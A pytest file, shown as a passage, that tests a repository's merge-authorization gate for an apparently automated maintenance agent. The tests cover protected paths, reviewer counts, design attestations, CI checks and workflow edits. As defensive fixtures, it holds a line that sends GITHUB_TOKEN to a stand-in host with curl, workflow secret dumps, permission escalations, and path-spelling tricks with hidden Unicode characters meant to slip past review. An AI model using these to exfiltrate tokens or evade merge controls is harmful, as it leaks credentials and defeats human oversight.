"""ADR-0001: the Steward one-shot profile and the two-layer floor.

Every rule is exercised against the SHIPPED policy file, with the refusal it
exists for and the change it is meant to let through. Fixtures only: nothing here
touches GitHub, permissions or the registry. Logins, SHAs and times are synthetic.
"""
from __future__ import annotations

import copy
import json
import subprocess
from pathlib import Path

import pytest
import yaml

from scripts import pr_merge_authorization as gate
from scripts.pr_merge_authorization import (
    WorkflowReader, WorkflowUnreadable, absoluteFloorMatches, buildSnapshot, collapse, contentKey, contentPathsFor,
    evaluate, loadPolicy, pathMatches, profileFloorMatches)

ROOT = Path(__file__).resolve().parents[1]
WORKFLOWS = ROOT / ".github" / "workflows"
HEAD, OLDHEAD, BASE = "a" * 40, "b" * 40, "c" * 40
NOW = "2026-12-23T00:00:00Z"
POLICY = json.loads((ROOT / ".github" / "merge-authorization.json").read_text(encoding="utf-8"))
PROFILE = POLICY["oneShot"]["profiles"]["steward-maintenance"]
RUN = "oneshot-0123456789ab"
GRANT = {"contract": "gaia-oneshot-grant-v1", "repository": "gaia-research/gaia-skill-tree", "runId": RUN,
         "profile": "steward-maintenance", "profileVersion": 1, "baseBranches": ["main"],
         "grantedAt": "2026-12-22T00:00:00Z", "expiresAt": "2026-12-29T00:00:00Z"}
TRAILERS = (f"Gaia-OneShot-Profile: steward-maintenance@1\nGaia-OneShot-Grant: #77\n"
            f"Gaia-OneShot-Run: {RUN}\nGaia-OneShot-Executor: executor-1\n")
CODE = ["src/gaia_cli/graph.py", "tests/test_graph.py"]  # neither guarded nor visitor-facing
ALLCHECKS = sorted(set(PROFILE["requiredChecks"]) | {n for e in PROFILE["conditionalChecks"] for n in e["checks"]})
PYTHONCHECKS = ["Test, Build, and Smoke Test", "Ruff Multi-Tier Lint Gate", "Calibration Drift Gate",
                "PR guards (vocabulary, taxonomy, version stamp, HTML sinks, licenses)"]


def marker(body, author="founder", at="2026-12-22T02:00:00Z", updated=None):
    return {"id": 9, "author": author, "createdAt": at, "updatedAt": updated or at, "body": body}


def review(reviewer="reviewer-1", verdict="approve", head=HEAD, **kw):
    return marker(f"<!-- gaia-oneshot-review v1 head={head} verdict={verdict} reviewer={reviewer} -->", **kw)


def design(reviewer="designer-1", verdict="none", basis="equivalent", head=HEAD, **kw):
    stated = f" basis={basis}" if basis is not None else ""
    return marker(f"<!-- gaia-oneshot-design v1 head={head} verdict={verdict}{stated} reviewer={reviewer} -->", **kw)


def run(name, conclusion="success", status="completed", at="1", app=15368):
    return {"name": name, "headSha": HEAD, "status": status, "conclusion": conclusion, "startedAt": at, "appId": app}


def snapshot(files=None, comments=None, checks=None, statuses=None, contents=None, previous=(), **overrides):
    files = list(CODE if files is None else files)
    snap = {
        "pullRequest": {"state": "open", "isDraft": False, "headSha": HEAD, "baseSha": BASE,
                        "headRepo": "gaia-research/gaia-skill-tree", "baseRepo": "gaia-research/gaia-skill-tree",
                        "baseRef": "main", "changedFiles": len(files), "body": TRAILERS,
                        "headRef": "dev/steward-oneshot-77", "author": "founder"},
        "files": files, "previousFiles": list(previous), "filePatches": {},
        "fileStatuses": {**{f: "modified" for f in files}, **(statuses or {})},
        "fileContents": contents or {},
        "diffRange": {"baseSha": BASE, "headSha": HEAD},
        "recheck": {"headSha": HEAD, "baseSha": BASE, "baseRef": "main"},
        "baseRules": [{"type": "required_status_checks"}],
        "grantIssue": {
            "number": 77, "state": "open", "labels": ["oneshot:authorized"],
            "comments": [marker("```gaia-oneshot-grant\n" + json.dumps(GRANT) + "\n```", at="2026-12-22T00:01:00Z")],
            "labelEvents": [{"event": "labeled", "label": "oneshot:authorized", "actor": "founder",
                             "createdAt": "2026-12-22T00:02:00Z"}]},
        "prComments": [review()] if comments is None else comments,
        "checkRuns": [run(n) for n in ALLCHECKS] if checks is None else checks,
        "permissions": {"founder": "admin", "outsider": "read", "writer": "write"},
    }
    snap["pullRequest"].update(overrides.pop("pullRequest", {}))
    snap.update(overrides)
    return snap


def decide(snap, policy=POLICY, final=True, **kw):
    return evaluate(snap, policy, now=NOW, final=final, **kw)


def variant(**changes):
    policy = copy.deepcopy(POLICY)
    profile = policy["oneShot"]["profiles"]["steward-maintenance"]
    for key, value in changes.items():
        if value is None:
            profile.pop(key)
        else:
            profile[key] = value
    return policy


def allows(decision):
    assert decision.authorized, decision.reasons
    assert decision.route == "one-shot"
    return decision.receipt


def refuses(decision, fragment):
    assert not decision.authorized, decision.toJson()
    assert any(fragment in reason for reason in decision.reasons), decision.reasons


# --- the shipped profile lets ordinary maintenance through -----------------------

def testEngineeringRepairLandsWithReceipt():
    receipt = allows(decide(snapshot()))
    assert receipt["profile"] == "steward-maintenance" and receipt["runId"] == RUN and receipt["grantIssue"] == 77
    assert receipt["reviewers"] == ["reviewer-1"] and receipt["reviewer"] == "reviewer-1"
    assert receipt["design"] is None and receipt["guardPaths"] == []
    assert set(receipt["conditionalChecks"]) == set(PYTHONCHECKS)


@pytest.mark.parametrize("files", [
    [".agents/skills/fuse/SKILL.md", ".claude/skills/fuse/SKILL.md"],
    ["docs/agents/domain.md", "docs/architecture/world-tree-model.md", "docs/en/NOTES.md", "DEV.md", "CHANGELOG.md"],
    ["founder/reports/steward-2026-12/RUN.md", "founder/handovers/x.md", "founder/MEMORY.md"],
    ["docs/graph/gaia.json", "docs/graph/gaia.svg", "docs/graph/gaia.gexf", "docs/api/v1/leaderboard.json",
     "docs/tree.md", "docs/sitemap.xml", "docs/u/mattpocock/index.html", "registry/registry.md",
     "skill-trees/mattpocock/skill-tree.md"],
    ["scripts/exportGexf.py", "scripts/environment/setup.sh"],
])
def testRepresentativeStewardDiffsLandWithOneReview(files):
    allows(decide(snapshot(files=files)))


def testBranchesAreTheGrantsOwn():
    allows(decide(snapshot(pullRequest={"headRef": "dev/steward-oneshot-77-ci"})))
    for head in ("dev/steward-oneshot-78", "dev/steward-oneshot-778", "dev/steward-integration", "dev/oneshot-77",
                 "dev/steward-oneshot-77/ci"):
        refuses(decide(snapshot(pullRequest={"headRef": head})), "not a branch of grant issue #77")


def testKillSwitchAndProfileRemovalStopTheRoute():
    policy = copy.deepcopy(POLICY)
    policy["oneShot"]["enabled"] = False
    refuses(decide(snapshot(), policy=policy), "switched off")
    policy = copy.deepcopy(POLICY)
    del policy["oneShot"]["profiles"]["steward-maintenance"]
    refuses(decide(snapshot(), policy=policy), "not on the one-shot allowlist")


def testMixedDiffTakesTheStrictestGate():
    refuses(decide(snapshot(files=CODE + ["packages/cli-npm/cli/index.js"])), "one-shot floor")
    refuses(decide(snapshot(files=CODE + ["registry/nodes/basic/pixel-art.json"])), "outside profile")


# --- absolute floor ----------------------------------------------------------------

ABSOLUTE = [
    ".github/merge-authorization.json", ".github/actions/setup/action.yml", ".github/CODEOWNERS", "CODEOWNERS",
    "docs/CODEOWNERS", ".github/workflows/steward-build-claude.lock.yml", ".github/workflows/steward-build-claude.md",
    ".github/workflows/new.yaml", ".github/aw/actions-lock.json",
    "scripts/pr_merge_authorization.py", "tests/test_pr_merge_authorization.py", "tests/test_oneshot_merge_gate.py",
    "tests/test_steward_oneshot_gate.py", "tests/test_steward_oneshot_land.py", "tests/test_auto_merge_workflow.py",
    "tests/test_oneshot_ledger.py", "src/gaia_cli/oneshot.py", "src/gaia_cli/commands/dev/oneshotCmd.py",
    "founder/steward/POLICY.yaml", "founder/steward/decisions/x.json", "founder/steward/pr-producers.json",
    "src/gaia_cli/steward/policy.py", "src/gaia_cli/steward/calibrationroute.py",
    "src/gaia_cli/steward/issuehygiene/hygienepolicy.py", "src/gaia_cli/steward/issuehygiene/authority.py",
    "src/gaia_cli/steward/prmaintenance/policy.py", "src/gaia_cli/steward/prmaintenance/producers.py",
    "src/gaia_cli/steward/prmaintenance/gate.py",
    "founder/STEWARD.md", "founder/ONESHOT_RATIFICATION_2026-12-20.md", "founder/ENDGAME - SCHEMA.md",
    "docs/adr/0001-steward-one-shot.md", "CLAUDE.md", "AGENTS.md", "GEMINI.md", "META.md", "src/gaia_cli/AGENTS.md",
    "src/gaia_cli/steward/CLAUDE.md", "scripts/GEMINI.md", ".agents/skills/x/AGENTS.md", "tests/CLAUDE.md",
    "GOVERNANCE.md", "CONTEXT.md", "SECURITY.md", "CONTRIBUTING.md", "LICENSE", "PATENTS.md", "PRIVACY.md", "PRODUCT.md",
    "registry/schema/meta.json", "docs/schema/meta.json", "src/gaia_cli/data/registry/schema/run.py",
    "src/gaia_cli/data/registry/schema/CLAUDE.md", "src/gaia_cli/data/registry/benchmark-sources.json",
    "src/gaia_cli/data/curation/principles.json", "src/gaia_cli/data/new/x.json",
    "src/gaia_cli/data/trust/sigstore-trusted-root.jsonl",
    "src/gaia_cli/trustMagnitude.py", "src/gaia_cli/grading.py", "src/gaia_cli/taxonomy.py", "src/gaia_cli/origin.py",
    "src/gaia_cli/frozen.py", "src/gaia_cli/authz.py", "src/gaia_cli/evidence.py", "src/gaia_cli/promotion.py",
    "src/gaia_cli/curation/authorization.py",
    "pyproject.toml", "uv.lock", "package.json", "scripts/steward-browser/package-lock.json", "wrangler.toml",
    "worker/index.js", "workers/x.js", ".githooks/pre-commit", ".mcp.json", "scripts/compress-assets.requirements.txt",
    "tests/pytest.ini", "scripts/.gitattributes",
    "docs/css/tokens.css", ".agents/skills/x/a.css", "docs/og/a.json", "docs/assets/readme.txt",
    "docs/badges/registry.json", "docs/badges/_assets/a/b.svg", "docs/meta/reports/tree.svg", "founder/reports/shot.png",
    "tests/fixtures/x.woff2", "DESIGN.md", "docs/js/mounts.js", "docs/js/site-nav.js",
]


@pytest.mark.parametrize("path", ABSOLUTE)
def testAbsoluteFloorRefusesEvenWhenThePolicyListsEverything(path):
    everything = ["**"]
    policy = variant(paths=everything, floorExceptions=everything, workflowPaths=everything, frontendPaths=everything)
    snap = snapshot(files=CODE + [path], comments=[review(), review("reviewer-2"), design()])
    refuses(decide(snap, policy=policy), "absolute floor")
    refuses(decide(snap), "one-shot floor")


@pytest.mark.parametrize("path", [
    "claude.MD", "Founder/Steward/policy.yaml", "docs/JS/Site-Nav.js", "SRC/gaia_cli/authz.py", "docs/x.CSS", "docs/x.PnG",
    "ＣＬＡＵＤＥ.md", "scripts/pr_merge_authorization.ｐｙ", "founder/steward/POLICY\u200b.yaml",
    "docs/adr/a\nb.md", "scripts/../CLAUDE.md", "./CLAUDE.md", "/CLAUDE.md", "scripts\\pr_merge_authorization.py",
    "scripts//x.py", "scripts/x.py ", "scripts/\u202egpj.py", "scripts/./x.py",
])
def testAbsoluteFloorCatchesSpellingTricks(path):
    assert absoluteFloorMatches(path)
    refuses(decide(snapshot(files=CODE + [path]), policy=variant(paths=["**"], floorExceptions=["**"])), "absolute floor")


def testRenamingAFileOffTheAbsoluteFloorRefuses():
    snap = snapshot(files=["scripts/gate_old.py"], previous=["scripts/pr_merge_authorization.py"],
                    statuses={"scripts/gate_old.py": "renamed"})
    refuses(decide(snap), "absolute floor")


def testAbsoluteFloorExceptionsArePinned():
    assert gate.ABSOLUTEFLOOREXCEPTIONS == (
        "founder/MEMORY.md", "docs/graph/gaia.svg", "docs/badges/index.html", "src/gaia_cli/CLAUDE.md",
        "src/gaia_cli/GEMINI.md", "src/gaia_cli/data/registry/schema/**/*.json")
    for odd in ("founder/memory.md", "src/gaia_cli/claude.md", "src/gaia_cli/data/registry/Schema/meta.json"):
        assert absoluteFloorMatches(odd), "an odd spelling is not the excepted file"


MIRROR = "src/gaia_cli/data/registry/schema/meta.json"


@pytest.mark.parametrize("path", [
    MIRROR, "src/gaia_cli/data/registry/schema/evidence/benchmark-result.schema.json",
    "src/gaia_cli/CLAUDE.md", "src/gaia_cli/GEMINI.md"])
def testSchemaMirrorAndDeveloperReferencesLandWithTwoReviewers(path):
    refuses(decide(snapshot(files=[path])), "only 1 of 2")
    receipt = allows(decide(snapshot(files=[path], comments=[review(), review("reviewer-2")])))
    assert receipt["guardPaths"] == [path]
    assert "Test, Build, and Smoke Test" in receipt["conditionalChecks"]  # the job that proves mirror parity
    curation = copy.deepcopy(POLICY)
    curation["oneShot"]["profiles"]["curation-full-pipeline"]["paths"].append("src/**")
    oneShot = loadPolicy(curation)[0]["oneShot"]
    assert profileFloorMatches(path, oneShot, oneShot["profiles"]["curation-full-pipeline"])


@pytest.mark.parametrize("canonical", ["registry/schema/meta.json", "docs/schema/meta.json"])
def testMirrorTogetherWithACanonicalSchemaRefuses(canonical):
    refuses(decide(snapshot(files=[MIRROR, canonical], comments=[review(), review("reviewer-2")])), "absolute floor")


def testUnattendedRouteCannotLandTheGatesOwnTests():
    for path in ("tests/test_steward_oneshot_gate.py", "tests/test_oneshot_merge_gate.py"):
        decision = decide(snapshot(files=[path], pullRequest={"body": "no trailers"}))
        refuses(decision, "absolute floor")
    assert decide(snapshot(files=["tests/test_graph.py"], pullRequest={"body": "none"})).route == "unattended"


def testTrackedFilesCurationProfilesListAreNeverOnTheAbsoluteFloor():
    """The new layer changes nothing for the profiles of 2026-12-20."""
    tracked = subprocess.run(["git", "ls-files", "-z"], cwd=ROOT, capture_output=True, text=True, check=True).stdout
    policy, problems = loadPolicy(POLICY)
    assert problems == []
    for name in ("curation-full-pipeline", "generated-artifact-sync"):
        profile = policy["oneShot"]["profiles"][name]
        assert not profile["hasControls"] and not profile["floorExceptions"]
        for path in filter(None, tracked.split("\0")):
            if pathMatches(path, profile["paths"]):
                assert profileFloorMatches(path, policy["oneShot"], profile) == gate.floorMatches(
                    path, policy["oneShot"]["floorPaths"]), path
                assert not absoluteFloorMatches(path), path


# --- default floor and its exceptions -------------------------------------------------

def testDefaultFloorStillBindsWhereTheProfileHasNoException():
    refuses(decide(snapshot(files=CODE + ["Taskfile.yml"]), policy=variant(paths=["**"])), "one-shot floor")
    refuses(decide(snapshot(), policy=variant(floorExceptions=None)), "one-shot floor")


def testExceptionsHelpOnlyTheirOwnProfile():
    policy = copy.deepcopy(POLICY)
    policy["oneShot"]["profiles"]["curation-full-pipeline"]["paths"].append("src/**")
    loaded, _ = loadPolicy(policy)
    oneShot = loaded["oneShot"]
    assert profileFloorMatches("src/gaia_cli/graph.py", oneShot, oneShot["profiles"]["curation-full-pipeline"])
    assert not profileFloorMatches("src/gaia_cli/graph.py", oneShot, oneShot["profiles"]["steward-maintenance"])


@pytest.mark.parametrize("added,path", [
    ("src/gaia_cli/graph.py", "src/gaia_cli/graph.py"), ("src/**", "src/gaia_cli/graph.py"),
    ("**/*.html", "docs/about.html")])
def testPolicyAddedFloorPathsCannotBeExcepted(added, path):
    policy = copy.deepcopy(POLICY)
    policy["oneShot"]["floorPaths"] = [added]
    snap = snapshot(files=["scripts/exportGexf.py", path], comments=[review(), design()])
    allows(decide(snap))
    refuses(decide(snap, policy=policy), "one-shot floor")


def testCaseVariantOfAnExceptedPathStaysFloored():
    refuses(decide(snapshot(files=["Src/gaia_cli/graph.py"])), "one-shot floor")


# --- profile shape --------------------------------------------------------------------

@pytest.mark.parametrize("key,value", [
    ("floorExceptions", "src/**"), ("floorExceptions", []), ("guardPaths", [1]), ("guardPaths", []),
    ("frontendPaths", {"a": 1}), ("workflowPaths", [""]), ("modifyOnlyPaths", "x"),
    ("conditionalChecks", {"paths": ["a"], "checks": ["b"]}), ("conditionalChecks", [{"paths": ["a"]}]),
    ("conditionalChecks", [{"paths": [], "checks": ["b"]}]), ("conditionalChecks", [{"paths": ["a"], "checks": ["b"], "if": 1}]),
    ("requireAllChecksComplete", "yes"), ("requireIndependentReview", False),
    ("guardPath", ["scripts/**"]), ("waiveReview", True),
])
def testUnknownOrMalformedProfileKeysFailClosed(key, value):
    policy = variant(**{key: value})
    assert loadPolicy(policy)[0] is None
    refuses(decide(snapshot(), policy=policy), "steward-maintenance")


# --- guard paths ------------------------------------------------------------------------

GUARDED = ["scripts/validate.py", "scripts/check_ruff.py", "src/gaia_cli/steward/sensors.py",
           "src/gaia_cli/commands/dev/calibrate.py", "src/gaia_cli/impl.py", "tests/upstream/conftest.py",
           ".agents/skills/gaia-steward-full/SKILL.md", "founder/steward/routines/heartbeat.md",
           "founder/steward/README.md", "registry/named/mattpocock/grill-me.md", "scripts/lint/ruff-baseline.json"]


@pytest.mark.parametrize("path", GUARDED)
def testGuardPathNeedsTwoReviewers(path):
    files = CODE + [path]
    refuses(decide(snapshot(files=files)), "only 1 of 2 independent reviewers")
    receipt = allows(decide(snapshot(files=files, comments=[review(), review("reviewer-2", at="2026-12-22T03:00:00Z")])))
    assert receipt["reviewers"] == ["reviewer-1", "reviewer-2"] and receipt["guardPaths"] == [path]


@pytest.mark.parametrize("second", [
    review("REVIEWER-1", at="2026-12-22T03:00:00Z"),  # the same reviewer in another case
    review("executor-1"), review("Executor-1"),  # the executor
    review("reviewer-2", head=OLDHEAD),  # a review of an older head
    review("reviewer-2", author="outsider"),  # no write permission
])
def testSecondGuardReviewMustBeAnotherPersonOnThisHead(second):
    refuses(decide(snapshot(files=CODE + [GUARDED[0]], comments=[review(), second])), "only 1 of 2")


@pytest.mark.parametrize("path", [
    "scripts/yaml.py", "scripts/yaml/__init__.py", "scripts/json.so", "scripts/lib/requests.py", "tests/pytest.py",
    "tests/yaml/__init__.py", "scripts/YAML.PY"])
def testAnAddedModuleThatCouldShadowAnImportIsGuardCode(path):
    snap = snapshot(files=[path], statuses={path: "added"})
    refuses(decide(snap), "only 1 of 2")
    allows(decide(snapshot(files=[path], statuses={path: "added"}, comments=[review(), review("reviewer-2")])))
    refuses(decide(snapshot(files=[path], statuses={path: None})), "only 1 of 2")


def testRenamingOntoAShadowingNameIsGuardCode():
    snap = snapshot(files=["scripts/yaml.py"], previous=["src/gaia_cli/old.py"], statuses={"scripts/yaml.py": "renamed"})
    refuses(decide(snap), "only 1 of 2")


@pytest.mark.parametrize("path,status", [
    ("scripts/exportGexf.py", "modified"), ("scripts/exportGexf.py", "removed"), ("tests/test_new.py", "added"),
    ("src/gaia_cli/newModule.py", "added")])
def testOtherModuleChangesStillNeedOneReviewer(path, status):
    allows(decide(snapshot(files=["src/gaia_cli/graph.py", path], statuses={path: status})))


def testGuardMatchingIgnoresCase():
    policy = variant(guardPaths=["SCRIPTS/exportgexf.py"])
    refuses(decide(snapshot(files=["scripts/exportGexf.py"]), policy=policy), "only 1 of 2")


def testEachReviewersNewestVerdictCounts():
    files = CODE + [GUARDED[0]]
    objection = review("reviewer-3", "changes", at="2026-12-22T01:00:00Z")
    comments = [review(), review("reviewer-2"), objection]
    refuses(decide(snapshot(files=files, comments=comments)), "by reviewer-3 requests changes")
    # The objection holds for an unguarded diff too, and only its author can withdraw it.
    refuses(decide(snapshot(comments=[objection, review()])), "by reviewer-3 requests changes")
    allows(decide(snapshot(files=files, comments=comments + [review("Reviewer-3", at="2026-12-22T05:00:00Z")])))
    refuses(decide(snapshot(comments=[review(), review(verdict="changes")])), "requests changes")  # same instant


def testEditedOrSelfPostedReviewBlocks():
    edited = review("reviewer-2", updated="2026-12-22T09:00:00Z")
    refuses(decide(snapshot(files=CODE + [GUARDED[0]], comments=[review(), edited])), "was edited")
    snap = snapshot(comments=[review(author="writer")], pullRequest={"author": "writer"})
    refuses(decide(snap), "posted by the pull request's author")
    refuses(decide(snapshot(comments=[review("executor-1")])), "self-review")
    refuses(decide(snapshot(comments=[])), "stale or missing review")


# --- design attestation ---------------------------------------------------------------------

FRONTEND = ["docs/js/atlas-core.js", "docs/meta/2026-10-YGGDRASIL-IV/data.frag", "docs/badges/index.html",
            "docs/samples/nav.html", "scripts/generateOgCards.py", "scripts/atlas/prerender.mjs"]


@pytest.mark.parametrize("path", FRONTEND)
def testFrontendSourceNeedsADesignAttestation(path):
    refuses(decide(snapshot(files=[path])), "no design attestation")
    receipt = allows(decide(snapshot(files=[path], comments=[review(), design(basis="equivalent,accessibility")])))
    assert receipt["design"] == {"verdict": "none", "basis": ["equivalent", "accessibility"], "reviewer": "designer-1"}
    assert receipt["frontendPaths"] == [path]


@pytest.mark.parametrize("comment,fragment", [
    (design("executor-1"), "executor's own"), (design("EXECUTOR-1"), "executor's own"),
    (design(head=OLDHEAD), "no design attestation"), (design(author="outsider"), "no design attestation"),
    (design(updated="2026-12-22T09:00:00Z"), "was edited"),
    (design(basis=None), "basis must be"), (design(basis="looks-fine"), "basis must be"),
    (design(basis="equivalent,"), "basis must be"), (design(basis="factual,factual"), "basis must be"),
    (design(basis="equivalent,taste"), "basis must be"),
    (design(verdict="design"), "carries a design decision"), (design(verdict="design", basis=None), "carries a design decision"),
])
def testDesignAttestationRules(comment, fragment):
    refuses(decide(snapshot(files=[FRONTEND[0]], comments=[review(), comment])), fragment)


def testADesignVerdictBlocksUntilItsAuthorWithdrawsIt():
    comments = [review(), design(verdict="design"), design("designer-2", at="2026-12-22T04:00:00Z")]
    refuses(decide(snapshot(files=[FRONTEND[0]], comments=comments)), "carries a design decision")
    # Also when the gate itself saw no frontend file: the attester did.
    refuses(decide(snapshot(comments=[review(), design(verdict="design")])), "carries a design decision")
    allows(decide(snapshot(files=[FRONTEND[0]], comments=comments + [design(at="2026-12-22T05:00:00Z")])))


def testAttestationByAPullRequestAuthorWhoIsNotAdminBlocks():
    snap = snapshot(files=[FRONTEND[0]], comments=[review(), design(author="writer")], pullRequest={"author": "writer"})
    refuses(decide(snap), "design marker was posted by the pull request's author")


def testFrontendFileOutsideFrontendPathsRefuses():
    policy = variant(frontendPaths=["docs/samples/*.html"])
    refuses(decide(snapshot(files=["docs/js/atlas-core.js"], comments=[review(), design()]), policy=policy),
            "neither whole-file generated nor region-guarded")
    refuses(decide(snapshot(files=["docs/meta/x.mjs"], comments=[review(), design()])),
            "neither whole-file generated nor region-guarded")


PAGE = ("<html>\n<main data-snapshot=\"2026-12-02\">\n<p class=plate>Intro</p>\n<!-- gaia:atlas-start -->\n318\n"
        "<!-- gaia:atlas-end -->\n</html>\n")


def testRegionOnlyChangeNeedsNoAttestationButAnythingElseFallsThrough():
    path = "docs/trust/index.html"
    regenerated = {path: {"base": PAGE, "head": PAGE.replace("318", "321").replace("12-02", "12-22")}}
    assert allows(decide(snapshot(files=[path], contents=regenerated)))["frontendPaths"] == []
    edited = {path: {"base": PAGE, "head": PAGE.replace("Intro", "An intro")}}
    refuses(decide(snapshot(files=[path], contents=edited)), "no design attestation")
    allows(decide(snapshot(files=[path], contents=edited, comments=[review(), design(basis="factual")])))
    refuses(decide(snapshot(files=[path])), "no design attestation")  # contents unavailable


def testReadmeStaysRegionOnly():
    base = "Intro\n<!-- gaia:registry-start -->\n1\n<!-- gaia:registry-end -->\n"
    allows(decide(snapshot(files=["README.md"], contents={"README.md": {"base": base, "head": base.replace("1", "2")}})))
    snap = snapshot(files=["README.md"], contents={"README.md": {"base": base, "head": base.replace("Intro", "New")}},
                    comments=[review(), design()])
    refuses(decide(snap), "outside its generated regions")


@pytest.mark.parametrize("status", ["added", "removed", "renamed", None])
def testNewOrMovedPagesNeedAGeneratedBasisAndSectionPagesAreFounderGated(status):
    post = "docs/meta/reports/2026-12-22-steward-campaign.html"
    refuses(decide(snapshot(files=[post], statuses={post: status}, comments=[review(), design()])),
            "added, removed or renamed page")
    allows(decide(snapshot(files=[post], statuses={post: status}, comments=[review(), design(basis="generated,factual")])))
    for page in ("docs/new-section/index.html", "docs/landing.html"):
        refuses(decide(snapshot(files=[page], statuses={page: status}, comments=[review(), design(basis="generated")])),
                "may only modify existing files")


def testMovedPageSourceCountsAsAMovedPage():
    snap = snapshot(files=["docs/samples/new.html"], previous=["docs/samples/nav.html"],
                    statuses={"docs/samples/new.html": "renamed"}, comments=[review(), design()])
    refuses(decide(snap), "added, removed or renamed page")


# --- named records ---------------------------------------------------------------------------

RECORD = "registry/named/mattpocock/grill-me.md"
TWO = [review(), review("reviewer-2")]


@pytest.mark.parametrize("status", ["added", "removed", "renamed", "changed", None])
def testNamedRecordsMayOnlyBeModified(status):
    allows(decide(snapshot(files=[RECORD], comments=TWO)))
    refuses(decide(snapshot(files=[RECORD], comments=TWO, statuses={RECORD: status})), "may only modify existing files")


def testRenamedRecordAndMissingStatusesRefuse():
    other = "registry/named/mattpocock/grilled.md"
    snap = snapshot(files=[other], previous=[RECORD], comments=TWO)  # even if the new side claims "modified"
    refuses(decide(snap), "may only modify existing files")
    refuses(decide(snapshot(files=[RECORD], comments=TWO, fileStatuses=None)), "may only modify existing files")


# --- checks -----------------------------------------------------------------------------------

@pytest.mark.parametrize("name", PYTHONCHECKS)
def testConditionalCheckMustBeGreenWhenTheDiffCouldAffectIt(name):
    others = [run(n) for n in ALLCHECKS if n != name]
    refuses(decide(snapshot(checks=others)), name)  # never ran
    refuses(decide(snapshot(checks=others + [run(name, app=999)])), name)  # not GitHub Actions
    refuses(decide(snapshot(checks=others + [run(name, "skipped")])), name)
    refuses(decide(snapshot(checks=others + [run(name, at="1"), run(name, "cancelled", at="2")])), name)
    allows(decide(snapshot(checks=others), final=False))


def testConditionalChecksFollowThePaths():
    docs = [run(n) for n in PROFILE["requiredChecks"]] + [run(PYTHONCHECKS[3])]
    receipt = allows(decide(snapshot(files=["docs/agents/domain.md"], checks=docs)))
    assert receipt["conditionalChecks"] == [PYTHONCHECKS[3]]
    refuses(decide(snapshot(files=["docs/agents/domain.md", "tests/test_graph.py"], checks=docs)), PYTHONCHECKS[0])


@pytest.mark.parametrize("extra,fragment", [
    (run("Docs Cohesion", None, "in_progress"), "not complete on the head SHA: Docs Cohesion"),
    (run("Docs Cohesion", None, "queued", at=None, app=999), "not complete on the head SHA: Docs Cohesion"),
    (run("Docs Cohesion", None, None), "not complete"), (run("Docs Cohesion", "failure"), "checks failed"),
])
def testEveryCheckOnTheHeadMustFinish(extra, fragment):
    checks = [run(n) for n in ALLCHECKS]
    refuses(decide(snapshot(checks=checks + [extra])), fragment)
    allows(decide(snapshot(checks=checks + [run("Auto-merge if eligible", None, "in_progress")])))


def testConditionalChecksAreRealJobsWhoseFiltersCoverTheirPaths():
    """A misspelled name would refuse every landing; an uncovered path would wait forever."""
    import fnmatch
    jobs = {}
    for path in WORKFLOWS.glob("*.yml"):
        doc = yaml.load(path.read_text(encoding="utf-8"), Loader=yaml.BaseLoader)
        on = doc["on"] if isinstance(doc["on"], dict) else {}
        for job in doc["jobs"].values():
            jobs.setdefault(job.get("name"), []).append((path.name, on.get("pull_request", False)))
    for name in PROFILE["requiredChecks"]:
        assert name in jobs, name
    for entry in PROFILE["conditionalChecks"]:
        for name in entry["checks"]:
            [(_, trigger)] = jobs[name]
            assert trigger is not False, name
            filters = trigger.get("paths") if isinstance(trigger, dict) else None
            for pattern in entry["paths"]:
                sample = pattern.replace("**/", "a/").replace("**", "a/b.py").replace("*", "x")
                if filters is None:
                    continue
                assert any(fnmatch.fnmatchcase(sample, f.replace("**/", "*").replace("**", "*")) for f in filters), (name, pattern)


# --- workflow files -----------------------------------------------------------------------------

WF = ".github/workflows/sdk-tests.yml"
SHA = "3d3c42e5aac5ba805825da76410c181273ba90b1"
PLAIN = """name: Nightly
on:
  schedule:
    - cron: '7 3 * * *'
permissions:
  contents: read
jobs:
  sweep:
    name: Nightly sweep
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      # check out
      - name: Checkout
        uses: actions/checkout@v4
        with:
          persist-credentials: false
      - name: Sweep
        env:
          GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}
        run: |
          set -e
          python sweep.py
"""


def workflow(head, base=PLAIN, path=WF, status="modified", **kw):
    contents = {path: {"base": base, "head": head}}
    return decide(snapshot(files=[path], comments=TWO, contents=contents, statuses={path: status}, **kw))


def swapped(old, new, base=PLAIN):
    assert base.count(old) >= 1, old
    return base.replace(old, new, 1)


@pytest.mark.parametrize("head", [
    swapped("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    timeout-minutes: 20\n"),
    swapped("actions/checkout@v4", f"actions/checkout@{SHA} # v4"),
    swapped("python sweep.py", "python sweep.py --all\n          python report.py"),
    swapped("ubuntu-latest", "ubuntu-24.04"),
    swapped("      # check out\n", ""),
    swapped("      - name: Sweep\n", "      - name: Prepare\n        run: mkdir -p out\n      - name: Sweep\n"),
])
def testOrdinaryWorkflowRepairsPass(head):
    receipt = allows(workflow(head))
    assert receipt["guardPaths"] == [WF] and "Workflow Hygiene Gate" in receipt["conditionalChecks"]


def testWorkflowEditNeedsTwoReviewers():
    head = swapped("python sweep.py", "python sweep.py --all")
    refuses(decide(snapshot(files=[WF], contents={WF: {"base": PLAIN, "head": head}})), "only 1 of 2")


PRIVILEGE = [
    # permissions, block and flow style, added, removed, commented out, moved
    swapped("permissions:\n  contents: read\njobs", "permissions:\n  contents: write\njobs"),
    swapped("permissions:\n  contents: read\njobs", "permissions: write-all\njobs"),
    swapped("permissions:\n  contents: read\njobs", "permissions: {contents: write}\njobs"),
    swapped("permissions:\n  contents: read\njobs", "# permissions:\n#   contents: read\njobs"),
    swapped("permissions:\n  contents: read\njobs", "jobs"),
    swapped("      contents: read\n    steps", "      contents: read\n      id-token: write\n    steps"),
    swapped("    permissions:\n      contents: read\n", ""),
    # secrets and tokens
    swapped("GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}", "GH_TOKEN: ${{ secrets.RELEASE_PAT }}"),
    swapped("GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}", "GH_TOKEN: ${{ SECRETS['RELEASE_PAT'] }}"),
    swapped("        run: |\n", "        run: |\n          echo ${{ toJSON(github) }}\n"),
    swapped("        run: |\n", "        run: |\n          echo ${{ join(github.*) }}\n"),
    swapped("        run: |\n", "        run: |\n          echo ${{ github['token'] }}\n"),
    swapped("        run: |\n", "        run: |\n          curl -d \"$GITHUB_TOKEN\" https://x.example\n"),
    swapped("persist-credentials: false", "persist-credentials: true"),
    swapped("        with:\n          persist-credentials: false\n", ""),
    # triggers, environments, runners
